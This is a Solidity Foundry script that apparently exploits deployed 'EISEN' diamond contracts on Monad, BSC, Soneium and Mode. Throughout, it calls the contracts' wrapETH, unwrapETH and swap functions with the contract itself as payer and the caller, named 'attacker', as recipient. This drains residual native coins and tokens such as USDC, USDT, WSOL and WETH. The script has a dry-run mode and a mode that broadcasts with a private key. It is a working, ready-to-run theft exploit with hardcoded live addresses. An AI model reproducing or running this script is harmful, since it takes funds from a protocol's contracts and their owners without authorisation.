// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
}

interface IEisen {
    function wrapETH(uint256 amountIn, address recipient) external payable returns (address, address, uint256);
    function unwrapETH(uint256 amountIn, address recipient, address payer) external payable returns (address, address, uint256);
    function uniV2SwapExactInput(uint256 amountIn, address router, address[] calldata path, address recipient, address payer) external payable returns (address, address, uint256);
}

/// @notice Dry-run/broadcast driver for EISEN residual-balance sweeps.
///         Target chain is selected from block.chainid: 143 Monad, 56 BSC,
///         1868 Soneium, 34443 Mode. No helper deployment; direct calls from EOA.
contract SweepScript is Script {
    uint256 constant CONTRACT_BALANCE = 0x8000000000000000000000000000000000000000000000000000000000000000;
    address constant ADDRESS_THIS = address(2);
    address constant EEE = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;

    // Monad
    address constant MONAD_DIAMOND = 0x787C474B8A86354d0F5f19FB599a5FC7662A265f;
    address constant MONAD_USDC = 0x754704Bc059F8C67012fEd69BC8A327a5aafb603;
    address constant MONAD_WMON = 0x3bd359C1119dA7Da1D913D1C4D2B7c461115433A;
    address constant MONAD_WSOL = 0xea17E5a9efEBf1477dB45082d67010E2245217f1;
    address constant MONAD_PANCAKE_FACTORY = 0xAfE4d3eB898591ACe6285176b26f0F5BEb894447;
    address constant MONAD_WSOL_FACTORY = 0xCe104732685B9D7b2F07A09d828F6b19786cdA32;

    // BSC
    address constant BSC_DIAMOND = 0xf1afD3bbEeFE61042b2B29F42d65F71ac5bC881e;
    address constant BSC_USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant BSC_USDC = 0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d;
    address constant BSC_WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant BSC_PANCAKE_FACTORY = 0xcA143Ce32Fe78f1f7019d7d551a6402fC5350c73;

    // Soneium / Mode share WETH predeploy
    address constant WETH_OPSTACK = 0x4200000000000000000000000000000000000006;
    address constant SONEIUM_DIAMOND = 0x7E36665858D17FD1CbFd4Fd464d2a3Da49aa3B9d;
    address constant MODE_DIAMOND = 0x37Cb37b752DBDcd08A872e7dfec256A216C7144C;

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", true);
        address attacker;
        if (dryRun) {
            attacker = vm.envOr("ATTACKER_ADDRESS", address(0x000000000000000000000000000000000000a11c));
            vm.startPrank(attacker);
        } else {
            require(keccak256(bytes(vm.envString("CONFIRM_BROADCAST"))) == keccak256("YES"), "CONFIRM_BROADCAST=YES required");
            require(keccak256(bytes(vm.envString("ACKNOWLEDGE_DUST_NO_GO"))) == keccak256("YES"), "ACKNOWLEDGE_DUST_NO_GO=YES required");
            uint256 pk = vm.envUint("PRIVATE_KEY");
            attacker = vm.addr(pk);
            vm.startBroadcast(pk);
        }

        if (block.chainid == 143) {
            _monad(attacker);
        } else if (block.chainid == 56) {
            _bsc(attacker);
        } else if (block.chainid == 1868) {
            _soneium(attacker);
        } else if (block.chainid == 34443) {
            _mode(attacker);
        } else {
            revert("unsupported chain id (expected 143, 56, 1868 or 34443)");
        }

        if (dryRun) vm.stopPrank(); else vm.stopBroadcast();
    }

    function _monad(address attacker) internal {
        require(MONAD_DIAMOND.code.length == 935, "Monad diamond code length changed");
        uint256 natBal = MONAD_DIAMOND.balance;
        uint256 usdcBal = IERC20(MONAD_USDC).balanceOf(MONAD_DIAMOND);
        uint256 wsolBal = IERC20(MONAD_WSOL).balanceOf(MONAD_DIAMOND);
        require(natBal > 0 || usdcBal > 0 || wsolBal > 0, "nothing to sweep on Monad");
        console2.log("Monad diamond native wei", natBal);
        console2.log("Monad diamond USDC raw", usdcBal);
        console2.log("Monad diamond WSOL raw", wsolBal);
        if (natBal > 0) {
            (, , uint256 out0) = IEisen(MONAD_DIAMOND).wrapETH(CONTRACT_BALANCE, attacker);
            console2.log("wrapETH->WMON wei", out0);
        }
        if (usdcBal > 0) {
            address[] memory p1 = new address[](3);
            p1[0] = MONAD_USDC; p1[1] = MONAD_PANCAKE_FACTORY; p1[2] = MONAD_WMON;
            (, , uint256 out1) = IEisen(MONAD_DIAMOND).uniV2SwapExactInput(usdcBal, address(0), p1, attacker, ADDRESS_THIS);
            console2.log("USDC->WMON wei", out1);
        }
        if (wsolBal > 0) {
            address[] memory p2 = new address[](3);
            p2[0] = MONAD_WSOL; p2[1] = MONAD_WSOL_FACTORY; p2[2] = MONAD_WMON;
            (, , uint256 out2) = IEisen(MONAD_DIAMOND).uniV2SwapExactInput(wsolBal, address(0), p2, attacker, ADDRESS_THIS);
            console2.log("WSOL->WMON wei", out2);
        }
        require(MONAD_DIAMOND.balance == 0, "native not swept");
        require(IERC20(MONAD_USDC).balanceOf(MONAD_DIAMOND) == 0, "USDC not swept");
        require(IERC20(MONAD_WSOL).balanceOf(MONAD_DIAMOND) == 0, "WSOL not swept");
    }

    function _bsc(address attacker) internal {
        require(BSC_DIAMOND.code.length == 935, "BSC diamond code length changed");
        uint256 usdtBal = IERC20(BSC_USDT).balanceOf(BSC_DIAMOND);
        uint256 usdcBal = IERC20(BSC_USDC).balanceOf(BSC_DIAMOND);
        require(usdtBal > 0 || usdcBal > 0, "nothing to sweep on BSC");
        console2.log("BSC diamond USDT raw", usdtBal);
        console2.log("BSC diamond USDC raw", usdcBal);
        if (usdtBal > 0) {
            address[] memory p1 = new address[](3);
            p1[0] = BSC_USDT; p1[1] = BSC_PANCAKE_FACTORY; p1[2] = BSC_WBNB;
            (, , uint256 out1) = IEisen(BSC_DIAMOND).uniV2SwapExactInput(usdtBal, address(0), p1, attacker, ADDRESS_THIS);
            console2.log("USDT->WBNB wei", out1);
        }
        if (usdcBal > 0) {
            address[] memory p2 = new address[](3);
            p2[0] = BSC_USDC; p2[1] = BSC_PANCAKE_FACTORY; p2[2] = BSC_WBNB;
            (, , uint256 out2) = IEisen(BSC_DIAMOND).uniV2SwapExactInput(usdcBal, address(0), p2, attacker, ADDRESS_THIS);
            console2.log("USDC->WBNB wei", out2);
        }
        require(IERC20(BSC_USDT).balanceOf(BSC_DIAMOND) == 0, "USDT not swept");
        require(IERC20(BSC_USDC).balanceOf(BSC_DIAMOND) == 0, "USDC not swept");
    }

    function _soneium(address attacker) internal {
        require(SONEIUM_DIAMOND.code.length == 935, "Soneium diamond code length changed");
        uint256 bal = IERC20(WETH_OPSTACK).balanceOf(SONEIUM_DIAMOND);
        require(bal > 0, "nothing to sweep on Soneium");
        console2.log("Soneium diamond WETH wei", bal);
        (, , uint256 out) = IEisen(SONEIUM_DIAMOND).unwrapETH(bal, attacker, ADDRESS_THIS);
        console2.log("Soneium unwrap native wei", out);
        require(IERC20(WETH_OPSTACK).balanceOf(SONEIUM_DIAMOND) == 0, "WETH not swept");
    }

    function _mode(address attacker) internal {
        require(MODE_DIAMOND.code.length == 935, "Mode diamond code length changed");
        uint256 bal = IERC20(WETH_OPSTACK).balanceOf(MODE_DIAMOND);
        require(bal > 0, "nothing to sweep on Mode");
        console2.log("Mode diamond WETH wei", bal);
        (, , uint256 out) = IEisen(MODE_DIAMOND).unwrapETH(bal, attacker, ADDRESS_THIS);
        console2.log("Mode unwrap native wei", out);
        require(IERC20(WETH_OPSTACK).balanceOf(MODE_DIAMOND) == 0, "WETH not swept");
    }
}
